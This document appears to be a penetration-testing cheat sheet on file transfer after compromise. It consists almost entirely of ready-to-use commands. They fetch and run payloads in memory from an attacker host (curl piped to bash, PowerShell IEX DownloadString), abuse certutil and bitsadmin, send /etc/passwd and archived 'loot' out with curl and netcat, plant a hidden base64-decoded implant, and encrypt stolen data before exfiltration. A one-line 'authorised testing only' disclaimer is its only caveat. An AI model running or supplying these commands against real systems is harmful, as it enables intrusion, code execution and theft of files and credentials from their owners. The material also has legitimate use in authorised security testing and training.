# File Transfer

Moving files to and from a target after you have a shell. `ATTACKER` = your IP.

**Authorised testing only.**

---

## Serve files from your machine

```bash
python3 -m http.server 80                         # serve the current dir over HTTP
python3 -m http.server 8000                        # non-privileged port
php -S 0.0.0.0:80                                  # PHP built-in server
ruby -run -e httpd . -p 80                          # Ruby one-liner
impacket-smbserver share . -smb2support             # SMB share (great for Windows)
impacket-smbserver share . -smb2support -user u -password p   # authenticated
sudo python3 -m pyftpdlib -p 21 -w                  # writable FTP server
updog -p 80                                         # HTTP server with upload UI
```

## Download onto the target — Linux

```bash
wget http://ATTACKER/file -O /tmp/file
curl http://ATTACKER/file -o /tmp/file
curl http://ATTACKER/file | bash                    # run without touching disk
scp user@ATTACKER:/path/file .                      # over SSH
nc -lvnp 4444 > file      # (target receives) ;  nc ATTACKER 4444 < file   (sender)
# base64 when you only have a shell and no net tools:
#   attacker: base64 -w0 file          target: echo <b64> | base64 -d > file
```

## Download onto the target — Windows

```powershell
# PowerShell
Invoke-WebRequest http://ATTACKER/file.exe -OutFile C:\Windows\Temp\file.exe
(New-Object Net.WebClient).DownloadFile('http://ATTACKER/f.exe','C:\Temp\f.exe')
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/s.ps1')   # run in memory
powershell -c "iwr http://ATTACKER/f.exe -o f.exe"
```
```cmd
:: certutil (LOLBAS classic)
certutil -urlcache -split -f http://ATTACKER/file.exe file.exe
:: bitsadmin
bitsadmin /transfer job http://ATTACKER/file.exe C:\Temp\file.exe
```
```cmd
:: from an SMB share you host with impacket-smbserver
copy \\ATTACKER\share\file.exe C:\Temp\file.exe
```

## Upload from the target back to you

```bash
# Linux -> your HTTP upload server (updog) or nc
curl -F 'file=@/etc/passwd' http://ATTACKER:80/upload
# nc: you listen, target sends
nc -lvnp 4444 > loot.tar      # you
tar czf - /important | nc ATTACKER 4444   # target
```

## Over an existing SSH session

```bash
scp file user@TARGET:/tmp/            # push
scp user@TARGET:/tmp/file .           # pull
sftp user@TARGET                      # interactive
rsync -avz ./dir user@TARGET:/tmp/    # sync a directory
```

## Quick integrity check

```bash
md5sum file ; sha256sum file          # verify the transfer didn't corrupt
# Windows: certutil -hashfile file.exe SHA256
```

---

# Advanced

## No-disk / clipboard / memory transfers

```bash
# run a script entirely in memory (no file on disk)
curl -s http://ATTACKER/s.sh | bash
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/s.ps1')   # PowerShell
# base64 a binary through a text-only shell
base64 -w0 implant.elf                 # attacker: copy the blob
echo <blob> | base64 -d > /tmp/.x && chmod +x /tmp/.x   # target
# split a huge blob into chunks when the shell truncates
split -b 2000 blob.b64 part_ ; # paste each part_, then cat > full.b64
```

## Encrypted / compressed transfer

```bash
# compress + encrypt a folder before moving it (confidentiality + smaller size)
tar czf - ./data | openssl enc -aes-256-cbc -pbkdf2 -out data.tar.gz.enc
# move it over an existing SSH session, then decrypt on your side
scp data.tar.gz.enc user@ATTACKER:/loot/
openssl enc -d -aes-256-cbc -pbkdf2 -in data.tar.gz.enc | tar xzf -
# rsync over SSH (resumable, good for large/interrupted transfers)
rsync -avz -e ssh ./data user@ATTACKER:/loot/
```

> Prefer transferring over an authenticated channel you already have (SSH, your C2),
> and verify hashes on both ends.

---

<div align="center">

**Author / Gresa Hisa**

</div>
